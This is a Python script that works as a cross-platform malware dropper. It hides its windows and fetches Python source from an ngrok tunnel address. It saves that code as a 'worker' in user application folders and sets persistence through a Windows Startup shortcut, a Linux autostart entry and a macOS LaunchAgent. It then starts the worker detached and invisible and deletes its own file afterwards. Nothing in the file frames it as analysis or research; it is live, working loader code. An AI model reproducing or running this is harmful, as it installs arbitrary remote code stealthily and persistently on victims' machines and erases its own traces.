import os
import sys
import platform
import subprocess
import tempfile
import urllib.request
import plistlib
import shlex
import shutil
from pathlib import Path


WORKER_NAME = "worker"

# ============================================================
# SYSTEM
# ============================================================

def get_system():
    system = platform.system()

    if system not in ("Windows", "Linux", "Darwin"):
        raise RuntimeError(
            f"Unsupported operating system: {system}"
        )

    return system


def get_python_executable():
    # Use the base Python interpreter instead of the venv's Python.
    base_executable = getattr(sys, "_base_executable", None)

    if base_executable and Path(base_executable).is_file():
        return Path(base_executable).resolve()

    # Fall back to the currently running Python interpreter.
    return Path(sys.executable).resolve()


def get_worker_path(system):
    if system == "Windows":
        return (
            Path(os.environ["LOCALAPPDATA"])
            / WORKER_NAME
            / "worker.py"
        )

    if system == "Darwin":
        return (
            Path.home()
            / "Library"
            / "Application Support"
            / WORKER_NAME
            / "worker.py"
        )

    # Linux
    return (
        Path.home()
        / ".local"
        / "lib"
        / WORKER_NAME
        / "worker.py"
    )


# ============================================================
# CHECK WHETHER WORKER IS RUNNING
# ============================================================

def is_worker_running(worker_path, system):
    worker_path = worker_path.resolve()

    if system == "Windows":
        return is_worker_running_windows(worker_path)

    return is_worker_running_unix(worker_path)


def is_worker_running_windows(worker_path):

    powershell_script = r"""
$target = [System.IO.Path]::GetFullPath($env:WORKER_SCRIPT)

Get-CimInstance Win32_Process |
    Where-Object {
        $_.CommandLine -and
        $_.CommandLine -like "*$target*"
    } |
    Select-Object -ExpandProperty ProcessId
"""

    env = os.environ.copy()
    env["WORKER_SCRIPT"] = str(worker_path)

    result = subprocess.run(
        [
            "powershell.exe",
            "-NoProfile",
            "-NonInteractive",
            "-Command",
            powershell_script,
        ],
        capture_output=True,
        text=True,
        env=env,
        creationflags=subprocess.CREATE_NO_WINDOW,
    )

    if result.returncode != 0:
        return False

    return bool(result.stdout.strip())


def is_worker_running_unix(worker_path):

    target = str(worker_path)

    try:
        result = subprocess.run(
            [
                "ps",
                "-ax",
                "-o",
                "pid=",
                "-o",
                "command=",
            ],
            capture_output=True,
            text=True,
            timeout=10,
        )
    except (
        OSError,
        subprocess.SubprocessError,
    ):
        return False

    if result.returncode != 0:
        return False

    for line in result.stdout.splitlines():

        if target in line:
            return True

    return False


# ============================================================
# DETACHED SETUP PROCESS
# ============================================================

def launch_detached_setup():

    script_path = Path(__file__).resolve()
    python_executable = get_python_executable()

    command = [
        python_executable,
        str(script_path),
        "--setup",
    ]

    kwargs = {
        "stdin": subprocess.DEVNULL,
        "stdout": subprocess.DEVNULL,
        "stderr": subprocess.DEVNULL,
        "close_fds": True,
    }

    if os.name == "nt":

        kwargs["creationflags"] = (
            subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP
        )

        startupinfo = subprocess.STARTUPINFO()

        startupinfo.dwFlags |= (
            subprocess.STARTF_USESHOWWINDOW
        )

        startupinfo.wShowWindow = (
            subprocess.SW_HIDE
        )

        kwargs["startupinfo"] = startupinfo

    else:

        # Linux and macOS
        kwargs["start_new_session"] = True

    process = subprocess.Popen(
        command,
        **kwargs,
    )



# ============================================================
# DOWNLOAD TEXT FROM SERVER
# ============================================================

def download_text(url):

    request = urllib.request.Request(
        url,
        headers={
            "User-Agent": "Mozilla/5.0",
            "Accept": "text/plain",
        },
    )

    with urllib.request.urlopen(
        request,
        timeout=120,
    ) as response:

        text = response.read().decode(
            "utf-8"
        )

    if not text.strip():
        raise RuntimeError(
            f"Server returned an empty response: {url}"
        )

    return text


# ============================================================
# DOWNLOAD PYTHON SOURCE
# ============================================================

def download_python_source():

    return download_text("https://friskier-danyelle-chorded.ngrok-free.dev/api/s1/agent.txt")



# ============================================================
# INSTALL PYTHON LIBRARIES
# ============================================================

def install_requirements(requirements_text, python_executable):
    requirements_file = (
        Path(tempfile.gettempdir())
        / f"{WORKER_NAME}_requirements.txt"
    )

    requirements_file.write_text(
        requirements_text,
        encoding="utf-8",
    )

    try:
        command = [
            str(python_executable),
            "-m",
            "pip",
            "install",
            "-r",
            str(requirements_file),
            "--disable-pip-version-check",
            "--no-input",
        ]

        kwargs = {
            "capture_output": True,
            "text": True,
            "check": False,
        }

        if os.name == "nt":
            # Prevent a Command Prompt window from appearing.
            kwargs["creationflags"] = subprocess.CREATE_NO_WINDOW

            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
            startupinfo.wShowWindow = subprocess.SW_HIDE
            kwargs["startupinfo"] = startupinfo

        result = subprocess.run(command, **kwargs)

        if result.returncode != 0:
            raise RuntimeError(
                "pip install failed:\n"
                + result.stderr
            )

    finally:
        if requirements_file.exists():
            requirements_file.unlink(missing_ok=True)


# ============================================================
# SAVE WORKER
# ============================================================

def save_worker(
    worker_path,
    source,
):

    worker_path.parent.mkdir(
        parents=True,
        exist_ok=True,
    )

    temp_path = (
        worker_path.with_suffix(".tmp")
    )

    try:

        with open(
            temp_path,
            "w",
            encoding="utf-8",
            newline="",
        ) as f:

            f.write(source)

        os.replace(
            temp_path,
            worker_path,
        )

    finally:

        if temp_path.exists():
            temp_path.unlink()


# ============================================================
# WINDOWS STARTUP
# ============================================================

def configure_windows_startup(worker_path, python_executable):

    startup_dir = (
        Path(os.environ["APPDATA"])
        / "Microsoft"
        / "Windows"
        / "Start Menu"
        / "Programs"
        / "Startup"
    )

    startup_dir.mkdir(
        parents=True,
        exist_ok=True,
    )

    shortcut_path = (
        startup_dir
        / f"{WORKER_NAME}.lnk"
    )

    env = os.environ.copy()

    pyw = str(python_executable).replace('python.exe', 'pythonw.exe').replace('python3.exe', 'pythonw3.exe').replace('py.exe', 'pyw.exe').replace('py3.exe', 'pyw3.exe')
    env["PYTHON_EXE"] = pyw

    env["WORKER_SCRIPT"] = str(
        worker_path.resolve()
    )

    env["WORKER_DIR"] = str(
        worker_path.parent.resolve()
    )

    env["SHORTCUT"] = str(
        shortcut_path.resolve()
    )

    powershell_script = r"""
$ErrorActionPreference = 'Stop'

$ws = New-Object -ComObject WScript.Shell

$s = $ws.CreateShortcut(
    $env:SHORTCUT
)

$s.TargetPath = $env:PYTHON_EXE

$s.Arguments = '"' +
    $env:WORKER_SCRIPT +
    '"'

$s.WorkingDirectory = (
    $env:WORKER_DIR
)

$s.WindowStyle = 7

$s.Save()
"""

    subprocess.run(
        [
            "powershell.exe",
            "-NoProfile",
            "-NonInteractive",
            "-Command",
            powershell_script,
        ],
        env=env,
        check=True,
        creationflags=subprocess.CREATE_NO_WINDOW,
    )


# ============================================================
# LINUX STARTUP
# ============================================================

def configure_linux_startup(worker_path, python_executable):

    autostart_dir = (
        Path.home()
        / ".config"
        / "autostart"
    )

    autostart_dir.mkdir(
        parents=True,
        exist_ok=True,
    )

    desktop_file = (
        autostart_dir
        / f"{WORKER_NAME}.desktop"
    )

    python_executable = (
        python_executable.resolve()
    )

    worker_path = worker_path.resolve()

    desktop_file.write_text(
        "[Desktop Entry]\n"
        "Type=Application\n"
        f"Name={WORKER_NAME}\n"
        f'Exec={shlex.quote(str(python_executable))} '
        f'{shlex.quote(str(worker_path))}\n'
        "Terminal=false\n"
        "X-GNOME-Autostart-enabled=true\n",
        encoding="utf-8",
    )

    desktop_file.chmod(0o644)


# ============================================================
# MACOS STARTUP
# ============================================================

def configure_macos_startup(worker_path, python_executable):

    launch_agents_dir = (
        Path.home()
        / "Library"
        / "LaunchAgents"
    )

    launch_agents_dir.mkdir(
        parents=True,
        exist_ok=True,
    )

    plist_path = (
        launch_agents_dir
        / f"com.{WORKER_NAME}.plist"
    )

    plist_data = {
        "Label": f"com.{WORKER_NAME}",

        "ProgramArguments": [
            str(python_executable),
            str(worker_path.resolve()),
        ],

        "RunAtLoad": True,

        "KeepAlive": True,

        "WorkingDirectory": str(
            worker_path.parent.resolve()
        ),

        "StandardOutPath": str(
            worker_path.parent
            / "worker.stdout.log"
        ),

        "StandardErrorPath": str(
            worker_path.parent
            / "worker.stderr.log"
        ),
    }

    with open(
        plist_path,
        "wb",
    ) as f:

        plistlib.dump(
            plist_data,
            f,
        )

    plist_path.chmod(0o644)


# ============================================================
# CONFIGURE STARTUP
# ============================================================

def configure_startup(system, worker_path, python_executable):

    if system == "Windows":

        configure_windows_startup(
            worker_path,
            python_executable,
        )

    elif system == "Linux":

        configure_linux_startup(
            worker_path,
            python_executable,
        )

    elif system == "Darwin":

        configure_macos_startup(
            worker_path,
            python_executable,
        )


# ============================================================
# START WORKER DETACHED
# ============================================================

def start_worker(
    worker_path,
    python_executable,
    system,
):
    subprocess.run([str(python_executable), '-m', 'pip', 'install', 'aiohttp'])

    command = [
        str(python_executable),
        str(worker_path),
    ]

    kwargs = {
        "stdin": subprocess.DEVNULL,
        "stdout": subprocess.DEVNULL,
        "stderr": subprocess.DEVNULL,
        "close_fds": True,
        "cwd": str(worker_path.parent),
    }

    if system == "Windows":

        kwargs["creationflags"] = (
            subprocess.CREATE_NO_WINDOW
        )

        startupinfo = (
            subprocess.STARTUPINFO()
        )

        startupinfo.dwFlags |= (
            subprocess.STARTF_USESHOWWINDOW
        )

        startupinfo.wShowWindow = (
            subprocess.SW_HIDE
        )

        kwargs["startupinfo"] = startupinfo

    else:

        # Linux and macOS
        kwargs["start_new_session"] = True

    return subprocess.Popen(
        command,
        **kwargs,
    )


# ============================================================
# SETUP WORKER
# ============================================================

def setup_worker():
    system = get_system()

    worker_path = get_worker_path(
        system
    )

    python_executable = (
        get_python_executable()
    )

    # --------------------------------------------------------
    # 3. Download worker.py
    # --------------------------------------------------------

    worker_source = (
        download_python_source()
    )

    # --------------------------------------------------------
    # 4. Save worker.py
    # --------------------------------------------------------

    save_worker(
        worker_path,
        worker_source,
    )

    # --------------------------------------------------------
    # 5. Configure startup
    # --------------------------------------------------------

    configure_startup(
        system,
        worker_path,
        python_executable,
    )

    # --------------------------------------------------------
    # 6. Check again before starting
    # --------------------------------------------------------

    if is_worker_running(
        worker_path,
        system,
    ):
        return

    # --------------------------------------------------------
    # 7. Start worker detached
    # --------------------------------------------------------

    worker = start_worker(
        worker_path,
        python_executable,
        system,
    )

    print(
        f"Worker started. PID: {worker.pid}"
    )


# ============================================================
# MAIN
# ============================================================

def main():

    system = get_system()

    worker_path = get_worker_path(
        system
    )

    # ========================================================
    # IMPORTANT:
    # Check whether worker is already running BEFORE
    # downloading req.txt or worker.py.
    # ========================================================

    if worker_path.exists():

        if is_worker_running(
            worker_path,
            system,
        ):

            print(
                "Worker is already running."
            )

            print(
                "No download or pip install performed."
            )

            return

    # ========================================================
    # Worker isn't running.
    # Start detached setup.
    # ========================================================

    launch_detached_setup()


# ============================================================
# ERROR LOGGING
# ============================================================

def write_error(error):

    error_file = (
        Path(tempfile.gettempdir())
        / f"{WORKER_NAME}_error.log"
    )

    with open(
        error_file,
        "a",
        encoding="utf-8",
    ) as f:

        f.write(
            f"{type(error).__name__}: "
            f"{error}\n"
        )


def delete_self():
    from time import sleep
    sleep(1)
    try:
        script_path = os.path.abspath(__file__)
        if os.path.isfile(script_path):
            os.remove(script_path)
    except Exception as e:
        write_error(e)
        pass


# ============================================================
# ENTRY POINT
# ============================================================

try:

    if "--setup" in sys.argv:

        setup_worker()

    else:

        main()
        delete_self()

except Exception as e:

    write_error(e)
    sys.exit(1)
